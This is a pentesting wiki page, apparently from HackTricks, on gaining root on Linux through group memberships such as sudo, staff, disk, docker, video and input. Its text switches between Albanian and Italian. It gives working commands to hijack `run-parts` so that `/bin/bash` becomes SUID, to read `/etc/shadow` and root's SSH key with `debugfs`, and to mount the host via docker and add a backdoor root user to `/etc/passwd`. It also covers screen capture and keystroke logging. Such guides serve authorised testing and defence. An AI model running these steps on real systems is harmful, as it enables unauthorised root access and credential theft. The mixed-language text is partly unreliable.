# <span class="translation-source-anchor" id="interesting-groups---linux-privesc"></span>Grupet interesante - Linux: ngritja e privilegjeve

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="sudoadmin-groups"></span>Grupet sudo/admin

### <span class="translation-source-anchor" id="pe---method-1"></span>**PE - Metoda 1**

**Ndonjëherë**, politika e sistemit **/etc/sudoers** (ose një skedar i përfshirë prej saj) përmban hyrje të tilla:<sup>[[3]](#references)</sup>

```bash
# Allow members of group sudo to execute any command
%sudo	ALL=(ALL:ALL) ALL

# Allow members of group admin to execute any command
%admin 	ALL=(ALL:ALL) ALL
```

Ciò significa che qualsiasi utente corrispondente a una delle due voci può eseguire qualsiasi comando come qualsiasi utente di destinazione tramite `sudo` (fatte salve le altre regole dei criteri).<sup>[[3]](#references)</sup>

In tal caso, per **diventare root basta eseguire**:

```
sudo su
```

Se `sudo -l` consente un'invocazione limitata di `adduser` con il solo nome utente, verifica se crea un gruppo primario con lo stesso nome che ancora non esiste. Un nuovo account in quel gruppo potrebbe ottenere privilegi se i criteri sudoers effettivi li concedono già a `%group`; verifica sia il comportamento di creazione del gruppo sia la regola relativa al gruppo prima di considerare questa una possibile via di escalation. Krijimi i një llogarie ndryshon sistemin, ndaj shqyrtoni fillimisht politikën.

### <span class="translation-source-anchor" id="pe---method-2"></span>PE - Metoda 2

Gjeni të gjitha binaret SUID dhe kontrolloni nëse ekziston binari **Pkexec**:

```bash
find / -perm -4000 2>/dev/null
```

Se **pkexec è un binario SUID**, può eseguire un programma come un altro utente solo quando polkit autorizza l'azione richiesta; il solo bit SUID non garantisce l'accesso root. Controlla i criteri installati e l'autorizzazione della sessione di destinazione invece di presumere che appartenere a **sudo** o **admin** sia sufficiente.<sup>[[4]](#references)[[5]](#references)</sup>

Per il percorso distinto di [CVE-2021-4034](https://www.qualys.com/2022/01/25/cve-2021-4034/pwnkit.txt), verifica innanzitutto che `pkexec` sia un file eseguibile **di proprietà di root e con bit SUID** . Un binario installato senza quel bit non costituisce l'escalation locale SUID descritta nell'avviso. Una stringa di versione upstream è solo un indizio: le distribuzioni possono [includere la correzione tramite backport in versioni precedenti del pacchetto](https://ubuntu.com/security/CVE-2021-4034), quindi controlla il pacchetto del fornitore installato e le mitigazioni prima di considerarlo vulnerabile.

[CVE-2021-3560](https://securitylab.github.com/advisories/GHSL-2021-074-polkit/) është një tjetër rrugë e polkit: një garë autorizimi D-Bus, jo një cenueshmëri SUID e `pkexec`. Esamina il pacchetto polkit del fornitore installato e verifica se un'azione D-Bus privilegiata raggiungibile può apportare una modifica utile; una procedura di creazione di account richiede anche un servizio adatto, come AccountsService, e l'accesso sudo di ogni nuovo gruppo dipende dai criteri sudo effettivi. Una versione di polkit segnalata o un servizio installato, da soli, indicano soltanto una possibile pista, soprattutto nei casi in cui i fornitori [includono le correzioni tramite backport](https://access.redhat.com/security/cve/cve-2021-3560). L'enumerazione passiva non dovrebbe attivare la race condition.

Në shpërndarjet që ende përdorin backend-in e vjetër Local Authority, kontrolloni rregullat e tij për grupet me:

```bash
cat /etc/polkit-1/localauthority.conf.d/*
```

I nomi dei gruppi pertinenti e i valori predefiniti variano a seconda della distribuzione; in questo caso un gruppo è utile solo se è indicato nei criteri locali.<sup>[[5]](#references)</sup>

Për t'u **bërë root, mund të ekzekutoni**:

```bash
pkexec "/bin/sh" #Authentication is required according to the local policy
```

Nëse provoni të ekzekutoni **pkexec** dhe shfaqet ky **gabim**:

```bash
polkit-agent-helper-1: error response to PolicyKit daemon: GDBus.Error:org.freedesktop.PolicyKit1.Error.Failed: No session for cookie
==== AUTHENTICATION FAILED ===
Error executing command as another user: Not authorized
```

In una sessione SSH senza un agente di autenticazione registrato, `pkexec` può restituire questo errore anche se i criteri consentirebbero altrimenti l'azione; la documentazione di polkit indica `pkttyagent` come agente di autenticazione testuale per le sessioni non desktop. Il comportamento esatto dipende dalla versione e dalla distribuzione, quindi verifica la policy locale e la configurazione dell'agente. Una soluzione alternativa segnalata per alcune versioni di NixOS usa **2 sessioni SSH diverse**.<sup>[[1]](#references)[[4]](#references)[[5]](#references)</sup>

Una ACL che nega a un account l'accesso a `su` disciplina quell'eseguibile, non ogni percorso verso un'azione autorizzata da un amministratore. Se le credenziali di un amministratore sono state esposte indipendentemente, verifica se la policy polkit effettiva consente un'azione distinta, come l'avvio di un servizio di sistema transitorio tramite `systemd-run`, quale identità accetta l'agente di autenticazione e quale identità userebbe il servizio risultante. [Polkit distingue l'autenticazione come proprietario della sessione da quella come amministratore](https://polkit.pages.freedesktop.org/polkit/polkit.8.html), mentre [systemd-run può richiedere un servizio transitorio al gestore di sistema](https://systemd.io/CONTROL_GROUP_INTERFACE/). Una voce nella cronologia, un comando installato o un file di policy leggibile, da soli, non dimostrano né l'autorizzazione né la validità delle credenziali; una verifica passiva non dovrebbe inviare credenziali né avviare un'unità.

```bash:session1
echo $$ #Step1: Get current PID
pkexec "/bin/bash" #Step 3, execute pkexec
#Step 5, if correctly authenticate, you will have a root session
```

```bash:session2
pkttyagent --process <PID of session1> #Step 2, attach pkttyagent to session1
#Step 4, you will be asked in this session to authenticate to pkexec
```

## <span class="translation-source-anchor" id="wheel-group"></span>Gruppo wheel

A volte una policy sudoers può contenere anche questa voce:

```
%wheel	ALL=(ALL:ALL) ALL
```

Ciò significa che qualsiasi utente corrispondente alla voce può eseguire qualsiasi comando come qualsiasi utente di destinazione tramite `sudo` (nel rispetto del resto della policy).<sup>[[3]](#references)</sup>

In tal caso, per **diventare root basta eseguire**:

```
sudo su
```

## <span class="translation-source-anchor" id="shadow-group"></span>Gruppo shadow

Nei sistemi in cui i permessi lo consentono, gli utenti del gruppo **shadow** possono **leggere** **/etc/shadow**; verifica i permessi effettivi e le ACL sul sistema di destinazione:<sup>[[6]](#references)[[7]](#references)</sup>

```
-rw-r----- 1 root shadow 1824 Apr 26 19:10 /etc/shadow
```

Quindi, leggi il file e prova a **decifrare alcuni hash**.

Una rapida precisazione sullo stato di blocco durante la classificazione degli hash:
- Le voci con `!` o `*` in genere non consentono l'accesso interattivo tramite password.
- `!hash` significa che la password è stata bloccata; i caratteri rimanenti rappresentano il campo della password prima del blocco.
- Un campo contenente `*` non è un hash `crypt(3)` valido e impedisce l'accesso UNIX tramite password; non dedurre da questo se in precedenza fosse stata impostata una password.
Questo è utile per classificare gli account anche quando l'accesso diretto è bloccato.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="staff-group"></span>Gruppo staff

**staff**: consente agli utenti di aggiungere modifiche locali al sistema (`/usr/local`) senza privilegi di root (si noti che gli eseguibili in `/usr/local/bin` si trovano nella variabile PATH di qualsiasi utente e possono «sovrascrivere» gli eseguibili omonimi in `/bin` e `/usr/bin`). Confrontalo con il gruppo «adm», più legato al monitoraggio e alla sicurezza.<sup>[[2]](#references)[[7]](#references)</sup>

Nelle configurazioni Debian in cui `/usr/local/bin` precede `/usr/bin` in `PATH` (come negli esempi seguenti), un comando senza percorso risolve prima la copia in `/usr/local/bin`; verifica il `PATH` effettivo sul sistema di destinazione.

```bash
$ echo $PATH
/usr/local/sbin:/usr/sbin:/sbin:/usr/local/bin:/usr/bin:/bin:/usr/local/games:/usr/games

# echo $PATH
/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
```

Se un processo privilegiato risolve un comando senza percorso tramite una directory `/usr/local/bin` scrivibile, sostituire quel comando può consentire l'esecuzione con i privilegi del processo; verifica il percorso effettivo e il meccanismo di attivazione prima di eseguire test.

Nei sistemi Ubuntu, `pam_motd` esegue script eseguibili tramite `run-parts --lsbsysinit` come root all'accesso; anche i processi cron possono usare `run-parts`, ma ciò dipende dalla distribuzione e dalla configurazione.<sup>[[10]](#references)[[11]](#references)</sup>

```bash
$ cat /etc/crontab | grep run-parts
17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly
25 6    * * *   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.daily; }
47 6    * * 7   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.weekly; }
52 6    1 * *   root    test -x /usr/sbin/anacron || { cd / && run-parts --report /etc/cron.monthly; }
```

Al nuovo accesso SSH, `pspy` può aiutare a verificare se questo percorso viene effettivamente invocato sul sistema bersaglio; consente di osservare le righe di comando dei processi senza privilegi di root.<sup>[[10]](#references)[[12]](#references)</sup>

```bash
$ pspy64
2024/02/01 22:02:08 CMD: UID=0     PID=1      | init [2]
2024/02/01 22:02:10 CMD: UID=0     PID=17883  | sshd: [accepted]
2024/02/01 22:02:10 CMD: UID=0     PID=17884  | sshd: [accepted]
2024/02/01 22:02:14 CMD: UID=0     PID=17886  | sh -c /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-motd.d > /run/motd.dynamic.new
2024/02/01 22:02:14 CMD: UID=0     PID=17887  | sh -c /usr/bin/env -i PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin run-parts --lsbsysinit /etc/update-motd.d > /run/motd.dynamic.new
2024/02/01 22:02:14 CMD: UID=0     PID=17888  | run-parts --lsbsysinit /etc/update-motd.d
2024/02/01 22:02:14 CMD: UID=0     PID=17889  | uname -rnsom
2024/02/01 22:02:14 CMD: UID=0     PID=17890  | sshd: mane [priv]
2024/02/01 22:02:15 CMD: UID=0     PID=17891  | -bash
```

**Sfruttamento**

```bash
# 0x1 Add a run-parts script in /usr/local/bin/
$ vi /usr/local/bin/run-parts
#! /bin/bash
chmod 4777 /bin/bash

# 0x2 Don't forget to add a execute permission
$ chmod +x /usr/local/bin/run-parts

# 0x3 start a new ssh sesstion to trigger the run-parts program

# 0x4 check premission for `u+s`
$ ls -la /bin/bash
-rwsrwxrwx 1 root root 1099016 May 15  2017 /bin/bash

# 0x5 root it
$ /bin/bash -p
```

## <span class="translation-source-anchor" id="disk-group"></span>Gruppo disk

L'appartenenza al gruppo **disk** può concedere accesso diretto ai dispositivi a blocchi e spesso è **quasi equivalente all'accesso root**; Debian la descrive come per lo più equivalente a root, ma verifica le autorizzazioni effettive dei dispositivi e la configurazione dello storage sul sistema bersaglio.<sup>[[7]](#references)</sup>

Tra i percorsi comuni dei dispositivi ci sono `/dev/sd*`, ma NVMe e altre configurazioni dello storage usano nomi diversi.

```bash
df -h #Find where "/" is mounted
debugfs /dev/sda1
debugfs: cd /root
debugfs: ls
debugfs: cat /root/.ssh/id_rsa
debugfs: cat /etc/shadow
```

`debugfs` opera su file system ext2/ext3/ext4; percorsi come `/root` e `/etc/shadow` menzionati sopra sono file all'interno del file system aperto, mentre il secondo argomento di `dump` è un percorso di output sul file system nativo.<sup>[[8]](#references)</sup> Per esempio, estrae `/tmp/asd1.txt` dal file system aperto e lo salva in `/tmp/asd2.txt` sul file system nativo:

```bash
debugfs /dev/sda1
debugfs:  dump /tmp/asd1.txt /tmp/asd2.txt
```

L'opzione `-w` apre il file system in lettura e scrittura, e il comando `write` copia un file nativo nel file system aperto. Evita di usarla su un file system montato e in uso, perché le modifiche dirette possono corromperlo; se possibile, lavora su un'immagine offline.<sup>[[8]](#references)</sup>

```bash
debugfs -w /dev/sda1
debugfs:  write /tmp/asd1.txt /tmp/asd2.txt
```

## <span class="translation-source-anchor" id="video-group"></span>Gruppo video

Con il comando `w` puoi scoprire **chi ha effettuato l'accesso al sistema** ; verrà mostrato un output simile al seguente.<sup>[[20]](#references)</sup>

```bash
USER     TTY      FROM             LOGIN@   IDLE   JCPU   PCPU WHAT
yossi    tty1                      22:16    5:13m  0.05s  0.04s -bash
moshe    pts/1    10.10.14.44      02:53   24:07   0.06s  0.06s /bin/bash
```

La voce **tty1** identifica la prima console virtuale Linux; da sola non dimostra che un utente sia fisicamente presente davanti alla macchina, soprattutto nei container o in altri ambienti.<sup>[[21]](#references)</sup>

Nei sistemi che espongono un dispositivo framebuffer leggibile, l'appartenenza al gruppo **video** può concedere l'accesso a tale dispositivo. L'interfaccia framebuffer di Linux documenta `/dev/fb0` come un dispositivo di memoria leggibile, che può essere copiato per acquisire un'istantanea dello schermo; il percorso `/sys/class/graphics/fb0/virtual_size` è disponibile solo se è presente il relativo attributo fbdev in sysfs, quindi verifica prima il sistema bersaglio.<sup>[[7]](#references)[[9]](#references)</sup>

```bash
cat /dev/fb0 > /tmp/screen.raw
cat /sys/class/graphics/fb0/virtual_size
```

Se la versione di **GIMP** installata include un importatore di dati grezzi, apri **`screen.raw`** con tale importatore; il supporto e i controlli variano a seconda della versione e del plug-in.<sup>[[22]](#references)</sup>

![Gruppo disk - Gruppo video: per aprire l'immagine grezza, puoi usare GIMP: seleziona il file screen.raw e scegli il tipo di file Dati immagine grezzi](<../../../images/image (463).png>)

Imposta larghezza e altezza dell'immagine in modo che corrispondano alla geometria del framebuffer; prova i formati pixel e i tipi di immagine disponibili finché l'output non risulta leggibile.<sup>[[9]](#references)</sup>

![Gruppo disk - Gruppo video: modifica quindi larghezza e altezza in base ai valori usati dallo schermo e prova diversi tipi di immagine (selezionando quello che visualizza meglio lo schermo)](<../../../images/image (317).png>)

## <span class="translation-source-anchor" id="input-group"></span>Gruppo input

Nei sistemi in cui il gruppo `input` dispone dell'accesso in lettura ai dispositivi per gli eventi della tastiera, un membro può osservare i tasti premuti direttamente da quel dispositivo. Verifica prima i permessi effettivi e l'ACL: una sessione locale attiva potrebbe invece ottenere l'accesso tramite un'ACL `uaccess`, e il solo nome del gruppo non garantisce l'accesso.<sup>[[23]](#references)[[24]](#references)</sup>

Individua il gestore `eventX` della tastiera, verifica che l'account corrente possa leggere il relativo nodo, quindi monitora un breve test autorizzato con `evtest`. **Non** usare `--grab`: acquisisce l'accesso esclusivo e può impedire ad altre applicazioni di ricevere input.<sup>[[25]](#references)[[26]](#references)</sup>

```bash
id -nG
cat /proc/bus/input/devices            # Match the keyboard name with its eventX handler
ls -l /dev/input/by-id/*event-kbd      # If persistent keyboard links exist
getfacl /dev/input/eventX             # Check effective group/seat ACL access
evtest /dev/input/eventX              # Stop with Ctrl-C after the test
```

`EV_KEY` segnala i codici dei tasti, non il testo risultante: il valore `1` indica la pressione, `0` il rilascio e `2` la ripetizione. Questo può rivelare i tasti digitati in un'altra sessione usando quella tastiera fisica, comprese le credenziali, ma non equivale di per sé all'accesso root. Un compositore desktop non annulla l'accesso al nodo del dispositivo grezzo.<sup>[[25]](#references)</sup>

Per controlli più ampi su identità e sessioni, consulta [utenti e sessioni](../user-and-session-triage.md).

## <span class="translation-source-anchor" id="root-group"></span>Gruppo root

L'appartenenza al gruppo **root** non assegna l'UID di root, ma i file scrivibili dal gruppo e di proprietà di `root` possono comunque essere rilevanti quando vengono utilizzati da servizi o librerie con privilegi. Verifica le autorizzazioni effettive del file e il suo utilizzo prima di considerarlo una possibile via di escalation dei privilegi.

**Verifica quali file possono essere modificati dai membri del gruppo root**:

```bash
find / -group root -perm -g=w 2>/dev/null
```

## <span class="translation-source-anchor" id="docker-group"></span>Gruppo Docker

L'appartenenza al gruppo `docker` concede accesso a livello root al daemon Docker nelle installazioni standard con privilegi di root. Poiché i bind mount sono in lettura e scrittura per impostazione predefinita, un utente che può controllare quel daemon può montare la `/` dell'host in un container e modificare i file dell'host; ciò equivale, di fatto, ad avere accesso root sull'host.<sup>[[13]](#references)[[14]](#references)[[15]](#references)</sup>

L'appartenenza ai gruppi potrebbe non essere sincronizzata tra `/etc/group`, `/etc/gshadow` e il token del processo corrente. Se un utente non compare in `id -nG` ma `newgrp docker` riesce, controlla il gruppo mostrato da `id` nella nuova shell e verifica se il socket Docker è effettivamente scrivibile e serve un daemon con privilegi di root. Il solo nome del gruppo non dimostra il controllo sull'host. Limita qualsiasi verifica automatizzata con `newgrp` per evitare che una richiesta di password blocchi l'enumerazione.

```bash
docker image #Get images from the docker service

#Get a shell inside a docker container with access as root to the filesystem
docker run -it --rm -v /:/mnt <imagename> chroot /mnt bash
#If you want full access from the host, create a backdoor in the passwd file
echo 'toor:$1$.ZcF5ts0$i4k6rQYzeegUkacRCvfxC0:0:0:root:/root:/bin/sh' >> /etc/passwd

#Ifyou just want filesystem and network access you can startthe following container:
docker run --rm -it --pid=host --net=host --privileged -v /:/mnt <imagename> chroot /mnt bash
```

Infine, se non ti piace nessuno dei suggerimenti precedenti, o per qualche motivo non funzionano (firewall dell'API Docker?), puoi sempre provare a **eseguire un container con privilegi ed evaderne** , come spiegato qui:

{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

Se hai i permessi di scrittura sul socket Docker, leggi [**questo post su come ottenere privilegi più elevati sfruttando il socket Docker**](../../linux-basics/linux-privilege-escalation/index.html#writable-docker-socket).

{{#ref}}
https://github.com/KrustyHack/docker-privilege-escalation
{{#endref}}

{{#ref}}
https://fosterelli.co/privilege-escalation-via-docker.html
{{#endref}}

## <span class="translation-source-anchor" id="lxclxd-group"></span>Gruppo lxc/lxd

{{#ref}}
lxd-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="adm-group"></span>Gruppo adm

Di solito, i **membri** del gruppo **`adm`** hanno i permessi per **leggere i file di log** situati in _/var/log/_.\
Pertanto, se hai compromesso un utente appartenente a questo gruppo, dovresti assolutamente **dare un'occhiata ai log**.<sup>[[7]](#references)</sup>

## <span class="translation-source-anchor" id="backup--operator--lp--mail-groups"></span>Gruppi backup / operator / lp / mail

Questi gruppi hanno significati specifici in base al servizio e alla distribuzione. Debian documenta `backup` per le operazioni di backup/ripristino delegate, `lp` per i daemon di stampa e `mail` per `/var/mail`; verifica quindi i permessi locali prima di considerare l'appartenenza al gruppo una via per ottenere privilegi.<sup>[[7]](#references)</sup>

Spesso rappresentano vettori di **individuazione di credenziali** piuttosto che vie dirette per ottenere i privilegi di root:
- **backup**: può esporre archivi contenenti configurazioni, chiavi, dump di database o token.
- **operator**: accesso operativo specifico della piattaforma, che può esporre dati sensibili di runtime.
- **lp**: le code e gli spool di stampa possono contenere il contenuto dei documenti.
- **mail**: gli spool di posta possono esporre link di reimpostazione, OTP e credenziali interne.

Tratta l'appartenenza a questo gruppo come un'esposizione di dati ad alto impatto e verifica il riutilizzo di password/token.

## <span class="translation-source-anchor" id="auth-group"></span>Gruppo auth

Su OpenBSD, quando S/Key è configurato, `/etc/skey` è di proprietà di `root:auth` e l'accesso ai suoi record richiede il gruppo `auth`; I record YubiKey sono archiviati in `/var/db/yubikey`.<sup>[[16]](#references)[[17]](#references)</sup> Una configurazione vulnerabile di OpenBSD 6.6 con S/Key o YubiKey abilitato consentiva agli utenti locali con privilegi `auth` di diventare root; Qualys documenta i prerequisiti e la catena di exploit, e il PoC collegato li implementa.<sup>[[18]](#references)[[19]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Autenticazione pkexec/pkttyagent senza sessione GUI (problema NixOS #18012)](https://github.com/NixOS/nixpkgs/issues/18012#issuecomment-335350903)
- [2] [SystemGroups - Wiki Debian](https://wiki.debian.org/SystemGroups)
- [3] [sudoers(5) — sudo — Pagine man di Debian](https://manpages.debian.org/bookworm/sudo/sudoers.5.en.html)
- [4] [pkexec — Manuale di riferimento di polkit](https://polkit.pages.freedesktop.org/polkit/pkexec.1.html)
- [5] [polkit — Manuale di riferimento di polkit](https://polkit.pages.freedesktop.org/polkit/polkit.8.html)
- [6] [shadow(5) — Pagina del manuale di Linux](https://man7.org/linux/man-pages/man5/shadow.5.html)
- [7] [Manuale per la sicurezza di Debian](https://www.debian.org/doc/manuals/securing-debian-manual/securing-debian-manual.en.pdf)
- [8] [debugfs(8) — Pagina del manuale di Linux](https://www.man7.org/linux/man-pages/man8/debugfs.8.html)
- [9] [Il dispositivo framebuffer — Documentazione del kernel Linux](https://docs.kernel.org/fb/framebuffer.html)
- [10] [update-motd(5) — Pagine man di Ubuntu](https://manpages.ubuntu.com/manpages/resolute/man5/update-motd.5.html)
- [11] [run-parts(8) — Pagine man di Debian](https://manpages.debian.org/unstable/debianutils/run-parts.8.en.html)
- [12] [pspy — Monitoraggio dei processi Linux senza privilegi](https://github.com/DominicBreuker/pspy)
- [13] [Docker Engine security](https://docs.docker.com/engine/security/)
- [14] [Gestire Docker come utente non root](https://docs.docker.com/engine/install/linux-postinstall)
- [15] [Esecuzione dei container — Documentazione Docker](https://docs.docker.com/engine/containers/run/)
- [16] [skey(5) — Pagine man di OpenBSD](https://man.openbsd.org/skey.5)
- [17] [login_yubikey(8) — Pagine man di OpenBSD](https://man.openbsd.org/login_yubikey.8)
- [18] [Vulnerabilità di autenticazione in OpenBSD — Avviso di sicurezza Qualys](https://www.openwall.com/lists/oss-security/2019/12/04/5)
- [19] [openbsd-authroot — PoC di exploit locale](https://raw.githubusercontent.com/bcoles/local-exploits/master/CVE-2019-19520/openbsd-authroot)
- [20] [w(1) — Pagina del manuale di Linux](https://man7.org/linux/man-pages/man1/w.1.html)
- [21] [Dispositivi allocati da Linux (versione 4.x+)](https://docs.kernel.org/6.16/admin-guide/devices.html)
- [22] [Importazione ed esportazione di immagini — documentazione di GIMP](https://docs.gimp.org/3.0/en/gimp-prefs-import-export.html)
- [23] [Indicazioni sulle autorizzazioni del dispositivo beep — sorgenti Debian](https://sources.debian.org/src/beep/1.4.9-1/PERMISSIONS.md)
- [24] [sd-login — manuale di systemd](https://freedesktop.org/software/systemd/man/latest/sd-login.html)
- [25] [Codici degli eventi di input — documentazione del kernel Linux](https://docs.kernel.org/5.18/input/event-codes.html)
- [26] [evtest(1) — pagine man di Debian](https://manpages.debian.org/bookworm/evtest/evtest.1.en.html)
{{#include ../../../banners/hacktricks-training.md}}
